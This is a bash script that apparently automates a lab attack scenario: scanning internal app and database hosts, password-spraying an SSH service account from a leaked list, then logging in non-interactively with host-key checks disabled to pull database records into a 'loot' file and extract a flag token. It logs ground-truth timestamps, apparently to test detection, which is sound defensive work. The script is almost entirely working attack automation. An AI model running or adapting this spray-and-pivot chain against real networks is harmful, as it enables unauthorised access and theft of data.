#!/bin/bash
# Reproducible east-west (server-to-server) scenario, launched from the
# compromised web server against the application and database tiers.
#   1. discover services on the app and database tiers
#   2. crack the service account on app by spraying the leaked password list
#   3. log into app and read the database records table through it
# Usage: attack.sh [fast|slow]      (scan rate; default fast)
RATE=${1:-fast}
APP=10.2.2.11
DB=10.2.3.11
USER=appsvc
LOOT=$HOME/loot.txt
TRUTH=$HOME/attack_truth.log

note(){ echo "$(date +%s) B $1 10.2.1.11 $2" >>"$TRUTH"; }

echo "=== [1] discovery (rate=$RATE) ==="
note scan "$APP,$DB"
~/.local/bin/scan.py --rate "$RATE" $APP $DB

echo "=== [2] credential access (password spray on $USER@$APP) ==="
note spray "$APP"
PW=$(~/.local/bin/sshspray.sh $USER $APP ~/passwords.txt | awk '/^FOUND/{print $NF}')
if [ -z "$PW" ]; then echo "spray failed - no password recovered (host may be isolated)"; exit 1; fi
echo "recovered password: $PW"

echo "=== [3] pivot: read the database through app ==="
note pivot "$DB"
rm -f "$LOOT"
EXP=$(mktemp)
cat > "$EXP" <<EXPECT
log_file -a $LOOT
set timeout 12
spawn ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null $USER@$APP /usr/local/bin/getdata.sh $DB
expect {
    -re {[Pp]assword:} { send "$PW\r"; exp_continue }
    eof
}
EXPECT
expect -f "$EXP"; rm -f "$EXP"

TOKEN=$(grep -oE 'DBFLAG=[0-9a-fA-F]+' "$LOOT" | head -1 | cut -d= -f2)
echo
if [ -n "$TOKEN" ]; then
    echo "=== done; database table staged at $LOOT on web ==="
    echo "RESULT db_token=$TOKEN"
else
    echo "pivot failed - no token recovered (host may be isolated)"
    exit 1
fi
